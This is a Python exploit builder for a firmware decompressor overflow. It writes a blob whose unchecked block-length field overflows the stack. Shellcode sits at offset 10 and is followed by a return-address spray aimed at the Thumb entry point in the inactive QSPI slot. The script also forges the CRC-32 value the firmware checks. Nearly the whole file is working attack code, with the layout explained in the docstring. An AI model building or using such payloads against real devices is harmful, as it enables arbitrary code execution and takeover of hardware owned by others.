#!/usr/bin/env python3
"""Build a `type 0x82` staging blob for the decompressor overflow.

Layout:
    0x00  u8   0x00            block kind seen by 0x54d40
    0x01  u32  block_len       read length, NOT checked against 0x1400
    0x05  u32  0x1000          uncompressed size -> takes the read path
    0x09  u8   padding
    0x0a  ...  shellcode.bin   executed from the inactive slot
    0x2a  ...  repeated u32    return-address spray for the stack

The file is written to the inactive firmware slot starting at offset 0, so
with shellcode.bin at offset 10 the entry point in the QSPI window is
`slot_base + 10`, reached through the Thumb address `slot_base + 11`
(0x1640000b for slot B).  Offset 9 would be odd: the core aligns the fetch
down and starts one byte early.

`D2` needs the CRC-32 of the whole file: init 0xFFFFFFFF, table at payload
0x194a44, final inversion (verified against 0x52424 under Unicorn).

Usage:
    python3 make_blob.py [--block-len 0x77600] [--slot 0x16400000] [out]
"""

from __future__ import annotations

import argparse
import pathlib
import struct
import sys

CRC_TABLE_OFFSET = 0x194A44
DEFAULT_PAYLOAD = "/tmp/opencode/payload.bin"
DEFAULT_OUT = "/tmp/opencode/stage82.bin"
HEADER = 9
SHELL_OFFSET = 10  # Thumb fetches at an even address; the branch target has bit0 set
ALIGN = 4


def crc_table(payload: bytes) -> list[int]:
    return [struct.unpack_from("<I", payload, CRC_TABLE_OFFSET + 4 * i)[0]
            for i in range(256)]


def crc32(data: bytes, table: list[int]) -> int:
    crc = 0xFFFFFFFF
    for byte in data:
        crc = table[(crc ^ byte) & 0xFF] ^ (crc >> 8)
    return crc ^ 0xFFFFFFFF


def build(block_len: int, shellcode: bytes, spray: int, table: list[int]) -> bytes:
    if block_len < HEADER + len(shellcode) + ALIGN:
        raise ValueError("block_len too small for the header and shellcode")
    blob = bytearray(block_len)
    blob[0] = 0x00
    struct.pack_into("<II", blob, 1, block_len, 0x1000)
    blob[SHELL_OFFSET:SHELL_OFFSET + len(shellcode)] = shellcode
    start = (SHELL_OFFSET + len(shellcode) + ALIGN - 1) & ~(ALIGN - 1)
    for off in range(start, block_len - 3, 4):
        struct.pack_into("<I", blob, off, spray)
    return bytes(blob)


def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--block-len", type=lambda s: int(s, 0), default=0x77600)
    ap.add_argument("--slot", type=lambda s: int(s, 0), default=0x16400000,
                    help="QSPI base of the inactive slot (B by default)")
    ap.add_argument("--payload", default=DEFAULT_PAYLOAD)
    ap.add_argument("--shellcode", default=str(pathlib.Path(__file__).parent / "shellcode.bin"))
    ap.add_argument("out", nargs="?", default=DEFAULT_OUT)
    args = ap.parse_args(argv[1:])

    payload = open(args.payload, "rb").read()
    shellcode = open(args.shellcode, "rb").read()
    entry = args.slot + SHELL_OFFSET
    blob = build(args.block_len, shellcode, entry | 1, crc_table(payload))
    digest = crc32(blob, crc_table(payload))
    pathlib.Path(args.out).write_bytes(blob)

    print(f"wrote {args.out}: {len(blob)} bytes")
    print(f"block length field: 0x{args.block_len:x}")
    print(f"uncompressed field: 0x1000")
    print(f"shellcode: {len(shellcode)} bytes at file offset 0x{SHELL_OFFSET:x}")
    print(f"slot base: 0x{args.slot:08x}, entry: 0x{entry | 1:08x}")
    print(f"D2 crc field: 0x{digest:08x}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
